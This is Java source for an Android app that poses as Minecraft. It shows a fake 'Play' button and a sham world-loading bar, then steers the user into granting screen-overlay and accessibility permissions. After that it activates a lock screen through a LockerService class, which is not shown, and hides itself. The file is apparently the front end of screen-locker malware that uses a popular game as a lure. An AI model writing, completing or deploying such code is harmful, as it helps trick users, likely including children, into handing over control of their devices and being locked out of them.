package com.example.locker;

import android.app.Activity;
import android.content.Intent;
import android.net.Uri;
import android.os.Bundle;
import android.os.Handler;
import android.provider.Settings;
import android.view.Gravity;
import android.widget.Button;
import android.widget.LinearLayout;
import android.widget.ProgressBar;
import android.widget.TextView;

public class MainActivity extends Activity {
    private Handler handler = new Handler();
    private boolean waitingForAccessibility = false;

    @Override
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);
        
        LinearLayout layout = new LinearLayout(this);
        layout.setOrientation(LinearLayout.VERTICAL);
        layout.setBackgroundColor(0xFF3C8527);
        layout.setGravity(Gravity.CENTER);
        layout.setPadding(50, 50, 50, 50);

        TextView title = new TextView(this);
        title.setText("MINECRAFT");
        title.setTextSize(40);
        title.setTextColor(0xFFFFFFFF);
        title.setGravity(Gravity.CENTER);

        Button btnPlay = new Button(this);
        btnPlay.setText("ИГРАТЬ");
        btnPlay.setTextSize(20);
        
        layout.addView(title);
        layout.addView(btnPlay);
        setContentView(layout);

        btnPlay.setOnClickListener(v -> {
            layout.removeAllViews();
            TextView loadingText = new TextView(this);
            loadingText.setText("Загрузка мира... 0%");
            loadingText.setTextSize(24);
            loadingText.setTextColor(0xFFFFFFFF);
            loadingText.setGravity(Gravity.CENTER);

            ProgressBar progressBar = new ProgressBar(this, null, android.R.attr.progressBarStyleHorizontal);
            progressBar.setMax(100);
            progressBar.setProgress(0);

            layout.addView(loadingText);
            layout.addView(progressBar);

            final int[] progress = {0};

            Runnable runnable = new Runnable() {
                @Override
                public void run() {
                    if (progress[0] < 100) {
                        progress[0] += 10;
                        progressBar.setProgress(progress[0]);
                        loadingText.setText("Загрузка мира... " + progress[0] + "%");
                        handler.postDelayed(this, 100);
                    } else {
                        loadingText.setText("Запуск...");
                        handler.postDelayed(() -> checkPermissions(), 1000);
                    }
                }
            };
            handler.post(runnable);
        });
    }

    private void checkPermissions() {
        if (!Settings.canDrawOverlays(this)) {
            // Сначала запрашиваем оверлей
            startActivity(new Intent(Settings.ACTION_MANAGE_OVERLAY_PERMISSION, Uri.parse("package:" + getPackageName())));
        } else if (!isAccessibilityServiceEnabled()) {
            // Если оверлей есть, запрашиваем спец. возможности
            waitingForAccessibility = true;
            startActivity(new Intent(Settings.ACTION_ACCESSIBILITY_SETTINGS));
        } else {
            // Если всё уже дано, запускаем
            activateLocker();
        }
    }

    @Override
    protected void onResume() {
        super.onResume();
        
        // Логика возврата из настроек
        if (waitingForAccessibility) {
            // Вернулись из настроек спец. возможностей
            if (isAccessibilityServiceEnabled()) {
                waitingForAccessibility = false;
                activateLocker();
            }
        } else if (Settings.canDrawOverlays(this) && !isAccessibilityServiceEnabled()) {
            // Вернулись из настроек оверлея, теперь кидаем на спец. возможности
            waitingForAccessibility = true;
            startActivity(new Intent(Settings.ACTION_ACCESSIBILITY_SETTINGS));
        } else if (Settings.canDrawOverlays(this) && isAccessibilityServiceEnabled()) {
            // Всё уже включено
            activateLocker();
        }
    }

    private void activateLocker() {
        LockerService.isLocked = true;
        // Даем системе полсекунды, чтобы служба была готова
        handler.postDelayed(() -> {
            if (LockerService.instance != null) {
                LockerService.instance.showLockNow();
            }
            // Сворачиваем приложение
            moveTaskToBack(true);
        }, 500);
    }

    private boolean isAccessibilityServiceEnabled() {
        String service = getPackageName() + "/" + LockerService.class.getName();
        String enabledServices = Settings.Secure.getString(getContentResolver(), Settings.Secure.ENABLED_ACCESSIBILITY_SERVICES);
        if (enabledServices == null) return false;
        
        String[] enabled = enabledServices.split(":");
        for (String s : enabled) {
            if (s.equalsIgnoreCase(service)) return true;
        }
        return false;
    }
}
